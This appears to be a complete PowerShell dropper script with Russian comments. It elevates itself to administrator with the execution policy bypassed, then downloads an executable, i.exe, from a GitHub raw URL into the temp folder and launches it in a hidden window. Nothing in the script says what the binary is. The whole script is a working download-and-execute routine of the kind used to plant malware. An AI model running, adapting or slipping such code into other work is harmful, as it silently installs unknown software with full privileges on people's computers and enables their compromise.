# === Проверка прав администратора ===
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -Verb RunAs -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`""
    exit
}

# === Дальше код выполняется только от админа ===
$url = "https://github.com/ShramC/new/raw/refs/heads/main/i.exe"
$out = "$env:TEMP\i.exe"

Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing -ErrorAction Stop
Start-Process -FilePath $out -WindowStyle Hidden -ErrorAction Stop
